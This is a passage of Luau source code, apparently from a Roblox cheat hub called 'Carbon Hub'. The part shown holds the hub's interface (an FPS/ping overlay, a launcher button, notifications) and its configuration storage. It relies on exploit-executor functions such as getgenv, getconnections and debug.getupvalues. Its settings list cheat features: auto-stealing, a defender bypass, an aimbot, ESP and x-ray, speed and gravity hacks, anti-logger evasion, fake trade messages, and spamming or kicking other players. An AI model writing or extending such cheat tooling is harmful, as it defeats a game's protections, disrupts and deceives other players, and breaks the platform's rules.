            local a, b = vals[i], vals[i + 1]
            seg.Visible = expanded and a ~= nil and b ~= nil
            if seg.Visible then
              local pw, ph = math.max(plotArea.AbsoluteSize.X, 1), math.max(plotArea.AbsoluteSize.Y, 1)
              local span = math.max(hi - lo, 1)
              local p1 = Vector2.new((i - 1) / math.max(#vals - 1, 1) * pw, ph - (a - lo) / span * ph)
              local p2 = Vector2.new(i / math.max(#vals - 1, 1) * pw, ph - (b - lo) / span * ph)
              local d = p2 - p1
              seg.Position = UDim2.fromOffset((p1.X + p2.X) / 2, (p1.Y + p2.Y) / 2)
              seg.Size = UDim2.fromOffset(d.Magnitude, 1.5)
              seg.Rotation = math.deg(math.atan2(d.Y, d.X))
            end
          end
        end
      end

      local metricConn
      local wmFrames = 0
      metricConn = trackConn(runSvc.Heartbeat:Connect(function(dt)
        if not wmFrame.Parent then
          metricConn:Disconnect()
          return
        end
        elapsed += dt
        wmFrames += 1
        if elapsed < 0.25 then
          return
        end
        local fps = wmFrames / math.max(elapsed, 0.001)
        elapsed = 0
        wmFrames = 0
        local ping = nil
        protectedCall(function()
          if localPlayer and localPlayer.GetNetworkPing then
            local np = localPlayer:GetNetworkPing()
            if type(np) == "number" and np == np and np > 0 then
              ping = np * 1000
            end
          end
          if not ping then
            local item = netStats.Network.ServerStatsItem["Data Ping"] or netStats.Network.ServerStatsItem["Data ping"]
            ping = item and item:GetValue()
          end
        end)

        local fpsCol = fps >= 50 and Color3.fromRGB(96, 214, 144)
          or fps >= 30 and Color3.fromRGB(240, 180, 84)
          or Color3.fromRGB(240, 96, 96)
        fpsValLbl.Text = string.format("%.0f fps", fps)
        fpsValLbl.TextColor3 = fpsCol
        pushSpark(fpsBars, fpsHist, math.clamp(fps / 60, 0.12, 1), fpsCol)

        if ping then
          local pingCol = ping <= 80 and Color3.fromRGB(96, 214, 144)
            or ping <= 160 and Color3.fromRGB(240, 180, 84)
            or Color3.fromRGB(240, 96, 96)
          pingValLbl.Text = string.format("%.0f ms", ping)
          pingValLbl.TextColor3 = pingCol
          pushSpark(pingBars, pingHist, math.clamp(ping / 250, 0.12, 1), pingCol)
        else
          pingValLbl.Text = "-- ms"
          pingValLbl.TextColor3 = CarbonTheme.SubText
        end

        table.insert(samples.fps, fps)
        if ping then
          table.insert(samples.ping, ping)
        end
        for _, list in pairs(samples) do
          if #list > sampleCap then
            table.remove(list, 1)
          end
        end
        if expanded then
          refreshTelemetryPanel()
        end
      end))

      local function toggleDrawer()
        expanded = not expanded
        refreshTelemetryPanel()
      end

      makeDraggable(wmFrame, dragHandle)
      trackConn(fpsBtn.MouseButton1Click:Connect(toggleDrawer))
      trackConn(pingBtn.MouseButton1Click:Connect(toggleDrawer))
      trackConn(wmFrame:GetPropertyChangedSignal("Position"):Connect(clampWatermark))
      trackConn(uiRoot:GetPropertyChangedSignal("AbsoluteSize"):Connect(refreshTelemetryPanel))
      trackConn(winFrame:GetPropertyChangedSignal("Visible"):Connect(refreshTelemetryPanel))
      carbonState.cleanups[#carbonState.cleanups + 1] = function()
        if metricConn then metricConn:Disconnect() end
      end
      carbonState.dropdownRefreshers[#carbonState.dropdownRefreshers + 1] = refreshTelemetryPanel
      profiler:Register("Watermark", "sync")
      profiler:Register("Main UI", "sync")
      refreshTelemetryPanel()
      task.defer(refreshTelemetryPanel)

      return {
        Instance = wmFrame,
        Set = function(_, txt) titleLbl.Text = tostring(txt) end,
        SetExpanded = function(_, val)
          expanded = val == true
          refreshTelemetryPanel()
        end,
        SelectMetric = function(_, kind)
          if kind == "fps" or kind == "ping" or kind == "all" then
            expanded = true
            refreshTelemetryPanel()
          end
        end,
      }
    end

    --// Sleek Carbon Dock Launcher Button
    function winApi:Launcher(lOpts)
      lOpts = lOpts or {}
      local dockBtn = makeUI("ImageButton", {
        Position = lOpts.Position or UDim2.new(0, 14, 0.5, 0),
        Size = UDim2.fromOffset(42, 42),
        Image = "",
        AutoButtonColor = false,
        BorderSizePixel = 0,
        ClipsDescendants = true,
        ZIndex = 16,
        Parent = uiRoot,
      })
      bindColor(dockBtn, "BackgroundColor3", "Raised")
      roundCorners(dockBtn, 999)
      addBorder(dockBtn, 1.4, true)

      if logoTexture then
        makeUI("ImageLabel", {
          AnchorPoint = Vector2.new(0.5, 0.5),
          Position = UDim2.fromScale(0.5, 0.5),
          Size = UDim2.fromOffset(26, 26),
          BackgroundTransparency = 1,
          Image = logoTexture,
          ZIndex = 17,
          Parent = dockBtn,
        })
      else
        local glyph = createCarbonLogo(dockBtn, 26)
        glyph.AnchorPoint = Vector2.new(0.5, 0.5)
        glyph.Position = UDim2.fromScale(0.5, 0.5)
        glyph.ZIndex = 17
      end

      attachButtonFeedback(dockBtn, dockBtn)
      makeDraggable(dockBtn, dockBtn)
      if userInput.TouchEnabled then
        if not lOpts.Position then
          dockBtn.Position = UDim2.new(1, -56, 1, -56)
        end
        dockBtn.ZIndex = 60
      end
      trackConn(dockBtn.MouseButton1Click:Connect(function()
        if not dockBtn:GetAttribute("CarbonHubDragged") then
          winApi:Toggle()
        end
      end))
      return { Instance = dockBtn }
    end

    --// Register window persistence (isolated key for main window)
    local winPersistKey = isSubwindow and (opts.Name or CarbonTheme.Name) or "CarbonHubMain"
    carbonState.windowControls[winPersistKey] = {
      getFrame = function() return winFrame end,
      getVisible = function() return winFrame.Visible end,
      setVisible = function(v) winFrame.Visible = v end,
    }
    local savedWin = carbonState.savedWindows[winPersistKey]
    if savedWin then
      if savedWin.pos then
        winFrame.Position = UDim2.new(savedWin.pos[1], savedWin.pos[2], savedWin.pos[3], savedWin.pos[4])
      end
      if savedWin.size and savedWin.size[1] and savedWin.size[1] > 0 then
        local w = savedWin.size[1]
        local h = savedWin.size[2] or 410
        if not isSubwindow then
          w = math.max(w, 260)
          h = math.max(h, 220)
        end
        winFrame.Size = UDim2.new(0, w, 0, h)
      end
    end
    return winApi
  end

  function CarbonUI:CreateWindow(opts)
    return createWindowInternal(opts, false)
  end

  --// Sleek Toast Notification
  function CarbonUI:Notify(opts)
    opts = type(opts) == "table" and opts or { Text = tostring(opts or "") }
    local duration = tonumber(opts.Duration) or 4
    local toast = makeUI("Frame", {
      Name = "CarbonHubNotification",
      AnchorPoint = Vector2.new(1, 1),
      Position = UDim2.new(1, 310, 1, -16),
      Size = UDim2.fromOffset(290, 60),
      BorderSizePixel = 0,
      ClipsDescendants = true,
      ZIndex = 90,
      Parent = carbonGui,
    })
    bindColor(toast, "BackgroundColor3", "Base")
    roundCorners(toast, 14)
    addBorder(toast, 1.3, true)

    local accentEdge = makeUI("Frame", {
      Position = UDim2.new(0, 0, 0.15, 0),
      Size = UDim2.new(0, 3, 0.7, 0),
      BackgroundColor3 = colorWhite,
      BorderSizePixel = 0,
      ZIndex = 92,
      Parent = toast,
    })
    roundCorners(accentEdge, 999)
    registerGradient(makeUI("UIGradient", {
      Rotation = 90,
      Color = getGradientColors("edge"),
      Parent = accentEdge,
    }), "edge")

    styleAccentText(makeUI("TextLabel", {
      Position = UDim2.fromOffset(16, 7),
      Size = UDim2.new(1, -28, 0, 15),
      BackgroundTransparency = 1,
      Font = CarbonTheme.FontBold,
      Text = opts.Title or CarbonTheme.Name,
      TextColor3 = CarbonTheme.Text,
      TextSize = 12,
      TextXAlignment = Enum.TextXAlignment.Left,
      ZIndex = 91,
      Parent = toast,
    }))

    bindColor(makeUI("TextLabel", {
      Position = UDim2.fromOffset(16, 24),
      Size = UDim2.new(1, -28, 1, -30),
      BackgroundTransparency = 1,
      Font = CarbonTheme.Font,
      Text = opts.Text or opts.Content or "",
      TextColor3 = CarbonTheme.Text,
      TextSize = 11,
      TextWrapped = true,
      TextXAlignment = Enum.TextXAlignment.Left,
      TextYAlignment = Enum.TextYAlignment.Top,
      ZIndex = 91,
      Parent = toast,
    }), "TextColor3", "Text")

    local timerBar = makeUI("Frame", {
      AnchorPoint = Vector2.new(0, 1),
      Position = UDim2.new(0, 12, 1, -3),
      Size = UDim2.new(1, -24, 0, 2),
      BackgroundColor3 = colorWhite,
      BorderSizePixel = 0,
      ZIndex = 92,
      Parent = toast,
    })
    roundCorners(timerBar, 999)
    registerGradient(makeUI("UIGradient", {
      Rotation = 0,
      Color = getGradientColors("edge"),
      Parent = timerBar,
    }), "edge")

    animate(toast, 0.2, { Position = UDim2.new(1, -16, 1, -16) }, Enum.EasingStyle.Quart)
    tweenSvc:Create(timerBar, TweenInfo.new(duration, Enum.EasingStyle.Linear), { Size = UDim2.new(0, 0, 0, 2) }):Play()

    task.delay(duration, function()
      if toast.Parent then
        local out = animate(toast, 0.18, { Position = UDim2.new(1, 310, 1, -16) }, Enum.EasingStyle.Quart)
        out.Completed:Wait()
        if toast.Parent then
          toast:Destroy()
        end
      end
    end)
    return toast
  end
end

do
  local sharedEnvironment = getgenv and getgenv() or {}
  if sharedEnvironment.CarbonHub and sharedEnvironment.CarbonHub.Destroy then
    local function fn_84()
      sharedEnvironment.CarbonHub.Destroy()
    end
    fn_84()
  end

  --// === Core Hub Runtime & Services ===
  local buildHub = function()
    local players2 = services.Players
    local replicatedStorage = services.ReplicatedStorage
    local runService3 = services.RunService
    local userInputService3 = services.UserInputService
    local world2 = workspace
    local localPlayer2 = players2.LocalPlayer
    local camera3 = world2.CurrentCamera
    local v_330 = getconnections
    local v_331 = debug and debug.getupvalues or getupvalues
    local v_332 = debug and debug.getprotos or getprotos
    local v_333 = debug and debug.getconstants or getconstants
    local color5 = Color3.new(1, 1, 1)

    --// === Settings & Profile Storage ===
    local settings = {
      autoStealBest = false,
      autoStealNearest = false,
      autoStealPriority = false,
      prioWindow = false,
      defenderBypassGrab = false,
      publicMethodGrab = false,
      speed = false,
      walkOn = false,
      stealOn = true,
      giantOn = true,
      carpetOn = false,
      _0b0b102fa328 = false,
      gravityOn = false,
      speedValue = 22,
      stealingSpeedValue = 31,
      giantSpeedValue = 40,
      carpetSpeedValue = 130,
      gravityValue = 196.2,
      infJump = false,
      antiRagdoll = true,
      antiAdminPanel = true,
      _9a46d16144eb = false,
      muteWalk = true,
      _987296024612 = {},
      actionsShown = {},
      actionsOrder = {},
      flyTool = "Auto",
      autoFlyToBase = false,
      _2f1d172c5f99 = true,
      _5fd1227f8648 = false,
      antiAttackDoge = true,
      antiGummyBear = true,
      webbypass = true,
      antiPaintball = true,
      _d9ffa35e1a25 = true,
      antiBoogieBomb = true,
      _e0a17647feba = true,
      antiBodySwap = true,
      autoDefense = false,
      safetyKick = false,
      eSPBrainrot = false,
      eSPPlayer = false,
      baseXray = false,
      baseXrayTransparency = 0.35,
      eSPRarities = { "Secret", "OG" },
      brainrotBox = false,
      brainrotBoxMode = "Corner",
      _6b49dc3fcb18 = true,
      brainrotName = true,
      _61dc44b8b183 = true,
      brainrotMeters = true,
      mineESP = false,
      cloneESP = false,
      deliveryESP = false,
      deliveryBypass = false,
      deliverySlow = false,
      deliveryShake = false,
      lockGUI = false,
      pubMethod = false,
      pubSlotESP = true,
      pubNextBaseESP = true,
      baseESP = false,
      allowedESP = true,
      baseTimerESP = true,
      miscESP = true,
      bulletTracers = true,
      hideRealProjectile = true,
      serverPosCham = false,
      selfChams = false,
      playerChams = true,
      waterSteps = false,
      footstepESP = false,
      footstepColor = { 255, 80, 80 },
      footstepLifetime = 4,
      playerBox = false,
      boxMode = "Corner",
      playerName = true,
      useDisplay = true,
      playerMeters = true,
      playerStealing = true,
      playerInvis = true,
      playerAttrs = true,
      eSPRenderer = "Auto",
      eSPTextSize = 16,
      eSPThickness = 2,
      eSPForceVisible = true,
      _24102418f5a7 = false,
      _98af604c9cf5 = true,
      iconAdmin = true,
      iconGiant = true,
      iconFlash = true,
      fOVEnabled = false,
      fOV = 80,
      stretchValue = 1,
      menuKey = "LeftControl",
      quickHide = false,
      quickHideKey = "RightControl",
      priorityKeys = {},
      priorityTracer = true,
      kickNoCmds = false,
      leaveAfterBalloon = false,
      leaveOnSteal = false,
      autoLeaveTimer = false,
      kickThirdPlayer = false,
      antiIntruder = false,
      intruderCmds = { "balloon" },
      defCmds1 = { "balloon" },
      defCmds2 = { "ragdoll", "rocket", "inverse", "tiny", "balloon" },
      defMulti1 = { "balloon" },
      defMulti2 = { "ragdoll", "rocket", "inverse", "tiny" },
      spam1Cmds = { "ragdoll", "tiny", "inverse", "rocket" },
      spam2Cmds = { "ragdoll", "jail", "jumpscare" },
      maxRange = 999,
      semiHold = 1.3,
      semiGiant = false,
      semiSlot = 1,
      semiAlignCam = true,
      semiMoveMode = "Fast Walk",
      autoResetDesync = false,
      _8764459bce79 = false,
      autoSpamAfterSteal = false,
      stealSpamCmds = { "rocket", "tiny", "inverse" },
      autoTPonAllow = false,
      autoTPonUnlock = false,
      fakeTradeBlock = false,
      fakeTradeMsg = "",
      tradingPlazaBlock = false,
      fakeTradeMsg2 = "Unavailable",
      tradeListBlock = false,
      tradeListMsg = "",
      fakeTradeOverhead = "Unavailable",
      autoGiantPotion = false,
      _c0ce5e59534c = false,
      quickGrab = true,
      antiLogger = true,
      adminPanelOpen = false,
      adminSpammerOpen = false,
      intruderAlarm = false,
      hideAP = false,
      cmdCooldownsOpen = false,
      fPSBoost = false,
      extremeFPSBoost = false,
      minimap = false,
      selfFling = false,
      font = "Gotham",
      gUITransparency = 0,
    }
    local v_334
    local function fn_85()
      local rec_10 = {
        ActionsOrder = "actionsOrder",
        ActionsShown = "actionsShown",
        AdminPanelOpen = "adminPanelOpen",
        AdminSpammerOpen = "adminSpammerOpen",
        Aimbot = "_2f1d172c5f99",
        AimbotSpam = "_5fd1227f8648",
        AllowedESP = "allowedESP",
        AntiAdminPanel = "antiAdminPanel",
        AntiAttackDoge = "antiAttackDoge",
        ["AntiBee"] = "_d9ffa35e1a25",
        AntiBodySwap = "antiBodySwap",
        AntiBoogieBomb = "antiBoogieBomb",
        AntiGummyBear = "antiGummyBear",
        AntiIntruder = "antiIntruder",
        AntiLogger = "antiLogger",
        AntiPaintball = "antiPaintball",
        AntiRagdoll = "antiRagdoll",
        AutoDefense = "autoDefense",
        ["AutoDestroySentry"] = "_e0a17647feba",
        AutoFlyToBase = "autoFlyToBase",
        AutoGiantPotion = "autoGiantPotion",
        AutoLeaveTimer = "autoLeaveTimer",
        ["AutoRagdollTech"] = "_c0ce5e59534c",
        AutoResetDesync = "autoResetDesync",
        ["AutoResetCommands"] = "_987296024612",
        AutoResetOnRagdoll = "autoResetOnRagdoll",
        AutoSpamAfterSteal = "autoSpamAfterSteal",
        ["AutoStealBest"] = "autoStealBest",
        ["AutoStealNearest"] = "autoStealNearest",
        ["AutoStealPriority"] = "autoStealPriority",
        ["AutoStealOnJoin"] = "autoTPonAllow",
        AutoTPonAllow = "autoTPonAllow",
        AutoTPonUnlock = "autoTPonUnlock",
        ["AutoWalkAfterSteal"] = "_8764459bce79",
        ["AutoWalk"] = "_a6f72ea7316b",
        ["AutoWin"] = "_0100d2010c1b",
        BaseESP = "baseESP",
        BaseTimerESP = "baseTimerESP",
        ["BaseTimerDistance"] = "_24102418f5a7",
        ["BaseTimerHUD"] = "_98af604c9cf5",
        BaseXray = "baseXray",
        BaseXrayTransparency = "baseXrayTransparency",
        BoxMode = "boxMode",
        BrainrotBox = "brainrotBox",
        BrainrotBoxMode = "brainrotBoxMode",
        ["BrainrotGeneration"] = "_61dc44b8b183",
        ["BrainrotHighlight"] = "_5cce1e940a47",
        BrainrotMeters = "brainrotMeters",
        BrainrotName = "brainrotName",
        BulletTracers = "bulletTracers",
        ["CarpetAutoEquip"] = "_0b0b102fa328",
        CarpetOn = "carpetOn",
        CarpetSpeedValue = "carpetSpeedValue",
        CloneESP = "cloneESP",
        CmdCooldownsOpen = "cmdCooldownsOpen",
        DefCmds1 = "defCmds1",
        DefCmds2 = "defCmds2",
        DefMulti1 = "defMulti1",
        DefMulti2 = "defMulti2",
        DefenderBypassGrab = "defenderBypassGrab",
        DeliveryESP = "deliveryESP",
      DeliveryBypass = "deliveryBypass",
        DeliverySlow = "deliverySlow",
        DeliveryShake = "deliveryShake",
        ESPBrainrot = "eSPBrainrot",
        ESPForceVisible = "eSPForceVisible",
        ESPPlayer = "eSPPlayer",
        ESPRarities = "eSPRarities",
        ESPRenderer = "eSPRenderer",
        ESPTextSize = "eSPTextSize",
        ESPThickness = "eSPThickness",
        ExtremeFPSBoost = "extremeFPSBoost",
        ExtremeFPSDistance = "extremeFPSDistance",
        FOV = "fOV",
        FOVEnabled = "fOVEnabled",
        FPSBoost = "fPSBoost",
        FakeTradeBlock = "fakeTradeBlock",
        FakeTradeMsg = "fakeTradeMsg",
        FakeTradeMsg2 = "fakeTradeMsg2",
        FakeTradeOverhead = "fakeTradeOverhead",
        FlyTool = "flyTool",
        Font = "font",
        FootstepColor = "footstepColor",
        FootstepESP = "footstepESP",
        FootstepLifetime = "footstepLifetime",
        GUITransparency = "gUITransparency",
        GiantOn = "giantOn",
        GiantSpeedValue = "giantSpeedValue",
        GravityOn = "gravityOn",
        GravityValue = "gravityValue",
        HideAP = "hideAP",
        HideRealProjectile = "hideRealProjectile",
        IconAdmin = "iconAdmin",
        IconFlash = "iconFlash",
        IconGiant = "iconGiant",
        InfJump = "infJump",
        IntruderAlarm = "intruderAlarm",
        IntruderCmds = "intruderCmds",
        KickNoCmds = "kickNoCmds",
        KickThirdPlayer = "kickThirdPlayer",
        LeaveAfterBalloon = "leaveAfterBalloon",
        LeaveOnSteal = "leaveOnSteal",
        LockGUI = "lockGUI",
        ManualTrigger = "manualTrigger",
        ManualTriggerKey = "manualTriggerKey",
        MaxRange = "maxRange",
        MenuKey = "menuKey",
        MineESP = "mineESP",
        Minimap = "minimap",
        MiscESP = "miscESP",
        MuteWalk = "muteWalk",
        PlayerAttrs = "playerAttrs",
        PlayerBox = "playerBox",
        PlayerChams = "playerChams",
        PlayerInvis = "playerInvis",
        PlayerMeters = "playerMeters",
        PlayerName = "playerName",
        PlayerStealing = "playerStealing",
        PrioWindow = "prioWindow",
        PriorityKeys = "priorityKeys",
        PriorityTracer = "priorityTracer",
        PubMethod = "pubMethod",
        PubNextBaseESP = "pubNextBaseESP",
        PubSlotESP = "pubSlotESP",
        PublicMethodGrab = "publicMethodGrab",
        QuickGrab = "quickGrab",
        QuickHide = "quickHide",
        QuickHideKey = "quickHideKey",
        SafetyKick = "safetyKick",
        SelfChams = "selfChams",
        SelfFling = "selfFling",
        SemiAlignCam = "semiAlignCam",
        SemiGiant = "semiGiant",
        SemiHold = "semiHold",
        SemiMoveMode = "semiMoveMode",
        SemiSlot = "semiSlot",
        ServerPosCham = "serverPosCham",
        SetupDesync = "setupDesync",
        Spam1Cmds = "spam1Cmds",
        Spam2Cmds = "spam2Cmds",
        Speed = "speed",
        SpeedValue = "speedValue",
        StealOn = "stealOn",
        StealSpamCmds = "stealSpamCmds",
        StealingSpeedValue = "stealingSpeedValue",
        StretchValue = "stretchValue",
        TradeListBlock = "tradeListBlock",
        TradeListMsg = "tradeListMsg",
        TradingPlazaBlock = "tradingPlazaBlock",
        UseDisplay = "useDisplay",
        WalkOn = "walkOn",
        WaterSteps = "waterSteps",
        webbypass = "webbypass",
      }
      local tbl_32 = {}
      for k_20, el_35 in pairs(rec_10) do
        tbl_32[el_35] = k_20
      end
      return {
        key = function(p_292)
          return rec_10[p_292] or p_292
        end,
        migrate = function(p_293)
          if type(p_293) ~= "table" then
            return p_293
          end
          local tbl_33 = {}
          for k_21, el_36 in pairs(p_293) do
            if rec_10[k_21] == nil then
              tbl_33[k_21] = el_36
            end
          end
          for k_22, el_37 in pairs(p_293) do
            local v_335 = rec_10[k_22]
            if v_335 ~= nil and tbl_33[v_335] == nil then
              tbl_33[v_335] = el_37
            end
          end
          return tbl_33
        end,
        export = function(p_294)
          local tbl_34 = {}
          for k_23, el_38 in pairs(p_294) do
            tbl_34[tbl_32[k_23] or k_23] = el_38
          end
          return tbl_34
        end,
      }
    end
    v_334 = fn_85()
    local tbl_35, tbl_36, tbl_37, flag_19, v_336, fn_86, config2
    do
      local httpService2 = services.HttpService
      tbl_35 = {}
      tbl_36 = {}
      tbl_37 = {}
      flag_19 = false
      v_336 = nil
      fn_86 = function(p_295)
        local tbl_38 = {}
        local v_337 = math.floor(p_295.R * 255 + 0.5)
        local v_338 = math.floor(p_295.G * 255 + 0.5)
        local floor7 = math.floor
        local v_339 = p_295.B * 255 + 0.5
        tbl_38[1] = v_337
        tbl_38[2] = v_338
        do
          local values = table.pack(floor7(v_339))
          table.move(values, 1, values.n, 3, tbl_38)
        end
        return tbl_38
      end
      local v_340 = nil
      config2 = {
        active = nil,
        autoload = nil,
        list = {},
        dir = "Carbon/configs",
        state = "Carbon/state.json",
        _defaults = {},
      }
      for k_24, el_39 in pairs(settings) do
        config2._defaults[k_24] = el_39
      end
      config2._finite = function(p_296)
        return type(p_296) == "number"
          and p_296 == p_296
          and p_296 ~= math.huge
          and p_296 ~= -math.huge
      end
      config2._int = function(p_297, p_298)
        if not config2._finite(p_297) then
          return nil
        end
        if not (p_298 < p_297) then
          if not (p_297 < -p_298) then
            p_298 = p_297
          else
            p_298 = -p_298
          end
        end
        return math.floor(p_298)
      end
      config2._scale = function(p_299)
        if not config2._finite(p_299) then
          return 0
        end
        if p_299 > 10 then
          return 10
        end
        if p_299 < -10 then
          return -10
        end
        return p_299
      end
      config2._cf193 = function(p_300)
        local v_341 = config2._int(p_300, 255)
        if not v_341 or v_341 < 0 then
          return 0
        end
        return v_341
      end
      config2._cleanPos = function(p_301)
        if type(p_301) ~= "table" then
          return nil
        end
        local tbl_39 = {}
        for k_25, el_40 in pairs(p_301) do
          if k_25 == "pillKeys" then
            if type(el_40) == "table" then
              local tbl_40 = {}
              for k_26, el_41 in pairs(el_40) do
                if type(k_26) == "string" and type(el_41) == "string" and #el_41 <= 40 then
                  tbl_40[k_26] = el_41
                end
              end
              tbl_39.pillKeys = tbl_40
            end
          else
            local v_342 = type(k_25) == "string"
            if v_342 then
              local str_10 = "table"
              v_342 = type(el_40) == str_10
            end
            if v_342 then
              local v_343 = config2._int(el_40[1], 20000)
              local v_344 = config2._int(el_40[2], 20000)
              if v_343 and v_344 then
                local tbl_41 = {}
                local v_345 = config2._scale(el_40[3])
                local v_346 = config2._scale
                local v_347 = el_40[4]
                tbl_41[1] = v_343
                tbl_41[2] = v_344
                tbl_41[3] = v_345
                do
                  local values = table.pack(v_346(v_347))
                  table.move(values, 1, values.n, 4, tbl_41)
                end
                local v_348 = config2._int(el_40[5], 4000)
                if v_348 and v_348 > 0 then
                  tbl_41[5] = v_348
                  local v_349 = config2._int(el_40[6], 4000)
                  if v_349 and v_349 > 0 then
                    tbl_41[6] = v_349
                  end
                  local num_23 = 1
                  if config2._int(el_40[7], 1) == num_23 then
                    tbl_41[7] = 1
                  end
                end
                tbl_39[k_25] = tbl_41
              end
            end
          end
        end
        return tbl_39
      end
      config2._cleanWindows = function(p_302)
        if type(p_302) ~= "table" then
          return nil
        end
        local tbl_42 = {}
        for k_27, el_42 in pairs(p_302) do
          if type(k_27) == "string" and #k_27 <= 80 and type(el_42) == "table" then
            local rec_11 = { visible = el_42.visible and true or false }
            local str_11 = "table"
            if type(el_42.pos) == str_11 then
              local v_350 = config2._int(el_42.pos[2], 20000)
              local v_351 = config2._int(el_42.pos[4], 20000)
              if v_350 and v_351 then
                local tbl_43 = {}
                local v_352 = config2._scale(el_42.pos[1])
                local v_353 = config2._scale(el_42.pos[3])
                tbl_43[1] = v_352
                tbl_43[2] = v_350
                tbl_43[3] = v_353
                tbl_43[4] = v_351
                rec_11.pos = tbl_43
              end
            end
            if type(el_42.size) == "table" then
              local v_354 = config2._int(el_42.size[1], 4000)
              local v_355 = config2._int(el_42.size[2], 4000)
              if v_354 and v_355 and v_354 > 0 and v_355 > 0 then
                rec_11.size = { v_354, v_355 }
              end
            end
            tbl_42[k_27] = rec_11
          end
        end
        return tbl_42
      end
      config2._cleanPriorityKeys = function(p_303)
        local tbl_44 = {}
        local tbl_45 = {}
        if type(p_303) ~= "table" then
          return tbl_44
        end
        for idx_20 = 1, math.min(#p_303, 256) do
          local v_356 = p_303[idx_20]
          if
            type(v_356) == "string"
            and #v_356 <= 200
            and v_356:match("^[^|]+|[^|]+$")
            and not tbl_45[v_356]
          then
            tbl_45[v_356] = true
            tbl_44[#tbl_44 + 1] = v_356
          end
        end
        return tbl_44
      end
      config2._cleanConfig = function(p_304)
        local v_357 = v_334.migrate(p_304)
        if type(v_357) ~= "table" then
          return
        end
        for k_28, el_43 in pairs(v_357) do
          local v_358 = config2._defaults[k_28]
          local v_359 = type(el_43)
          if k_28 == "priorityKeys" and v_359 == "table" then
            settings.priorityKeys = config2._cleanPriorityKeys(el_43)
          elseif v_358 ~= nil and v_359 == type(v_358) then
            if v_359 == "boolean" then
              settings[v_334.key(k_28)] = el_43
            elseif v_359 == "number" then
              local v_360 = config2._int(el_43 * 1000, 1e9)
              if v_360 then
                local v_361 = v_360 / 1000
                settings[v_334.key(k_28)] = v_361
              end
            elseif v_359 == "string" then
              if #el_43 <= 200 then
                settings[v_334.key(k_28)] = el_43
              end
            elseif v_359 == "table" then
              local tbl_46 = {}
              local num_24 = 0
              for k_29, el_44 in pairs(el_43) do
                num_24 += 1
                if not (num_24 > 256) then
                  local v_362 = type(k_29) == "string" and #k_29 <= 80 or config2._finite(k_29)
                  local v_363 = type(el_44) == "boolean"
                    or type(el_44) == "string" and #el_44 <= 200
                    or config2._finite(el_44)
                  if v_362 and v_363 then
                    tbl_46[k_29] = el_44
                  end
                  continue
                end
                break
              end
              settings[v_334.key(k_28)] = tbl_46
            end
          end
        end
        if v_357.priorityKeys == nil and type(v_357.PriorityKey) == "string" then
          settings.priorityKeys = config2._cleanPriorityKeys({ v_357.PriorityKey })
        end
        if v_357.gUITransparency == nil and type(v_357.SeeThroughGUI) == "boolean" then
          settings.gUITransparency = v_357.SeeThroughGUI and 76 or 0
        end
        settings.gUITransparency = math.clamp(settings.gUITransparency, 0, 100)
        if config2._priorityChanged then
          config2._priorityChanged()
        end
      end
      config2._folders = function()
        local function fn_87()
          if makefolder and isfolder then
            if not isfolder("Carbon") then
              makefolder("Carbon")
            end
            if not isfolder(config2.dir) then
              makefolder(config2.dir)
            end
          end
        end
        fn_87()
      end
      config2._sanitize = function(p_305)
        local str_12 = tostring(p_305 or ""):gsub("[^%w%-_ ]", ""):gsub("%s+", "_")
        if str_12 == "" then
          str_12 = "config"
        end
        return str_12:sub(1, 40)
      end
      config2.exists = function(p_306)
        for _, el_45 in ipairs(config2.list) do
          if el_45.name == p_306 then
            return el_45
          end
        end
        return nil
      end
      config2._uniqueFile = function(p_307)
        local v_364 = config2._sanitize(p_307)
        local tbl_47 = {}
        for _, el_46 in ipairs(config2.list) do
          tbl_47[el_46.file] = true
        end
        local num_25 = 1
        local v_365 = v_364
        while tbl_47[v_365 .. ".json"] do
          num_25 += 1
          v_365 = v_364 .. "_" .. num_25
        end
        return v_365 .. ".json"
      end
      config2.names = function()
        local tbl_48 = {}
        for _, el_47 in ipairs(config2.list) do
          tbl_48[#tbl_48 + 1] = el_47.name
        end
        return tbl_48
      end
      config2._saveState = function()
        local function fn_88()
          if not writefile then
            return
          end
          config2._folders()
          writefile(
            config2.state,
            httpService2:JSONEncode({
              active = config2.active,
              autoload = config2.autoload,
              list = config2.list,
            })
          )
        end
        fn_88()
      end
      config2._saveState = profiler:Wrap("Config / Save state", config2._saveState, "elapsed")
      config2._snapshot = function()
        local tbl_49 = {}
        for k_30, el_48 in pairs(tbl_36) do
          local position11 = el_48.Position
          local size9 = el_48.Size
          local v_366 = el_48:GetAttribute("CarbonHubFullH")
          local tbl_50 = {}
          local offset3 = position11.X.Offset
          local offset4 = position11.Y.Offset
          local scale3 = position11.X.Scale
          local scale4 = position11.Y.Scale
          local offset5 = size9.X.Offset
          v_366 = v_366 or size9.Y.Offset
          local v_367 = el_48:GetAttribute("CarbonHubManual") and 1 or 0
          tbl_50[1] = offset3
          tbl_50[2] = offset4
          tbl_50[3] = scale3
          tbl_50[4] = scale4
          tbl_50[5] = offset5
          tbl_50[6] = v_366
          tbl_50[7] = v_367
          tbl_49[k_30] = tbl_50
        end
        local tbl_51 = {}
        for idx_21 = 1, #tbl_37 do
          local v_368 = tbl_37[idx_21]
          if v_368.name and v_368.key then
            tbl_51[v_368.name] = v_368.key.Name
          end
        end
        tbl_49.pillKeys = tbl_51
        return {
          config = settings,
          accent = fn_86(CarbonTheme.Accent),
          accent2 = fn_86(CarbonTheme.Accent2),
          keybinds = CarbonUI:GetKeybinds(),
          pos = tbl_49,
          windows = CarbonUI:GetWindows(),
        }
      end
      config2._snapshot = profiler:Wrap("Config / Snapshot", config2._snapshot, "sync")
      config2._apply = function(p_308)
        local str_13 = "table"
        if type(p_308) ~= str_13 then
          return
        end
        config2._cleanConfig(p_308.config)
        settings.semiMoveMode = "Fast Walk"
        if type(settings.font) == "string" then
          local function fn_89()
            CarbonUI:SetFont(settings.font)
          end
          fn_89()
        end
        local str_15 = "table"
        if type(p_308.keybinds) == str_15 then
          local function fn_92()
            CarbonUI:LoadKeybinds(p_308.keybinds)
          end
          fn_92()
        end
        local v_373 = config2._cleanPos(p_308.pos)
        if v_373 then
          tbl_35 = v_373
        end
        local v_374 = config2._cleanWindows(p_308.windows)
        if v_374 then
          v_336 = v_374
          carbonState.savedWindows = v_374
        end
      end
      config2._apply = profiler:Wrap("Config / Apply", config2._apply, "elapsed")
      config2._activePath = function()
        local v_375 = config2.active and config2.exists(config2.active)
        if not v_375 then
          do
            return nil
          end
        end
        return config2.dir .. "/" .. v_375.file
      end
      config2.read = function(p_309)
        local v_376 = config2.exists(p_309)
        if not v_376 then
          return nil
        end
        local v_377 = nil
        local function fn_93()
          local v_378 = config2.dir .. "/" .. v_376.file
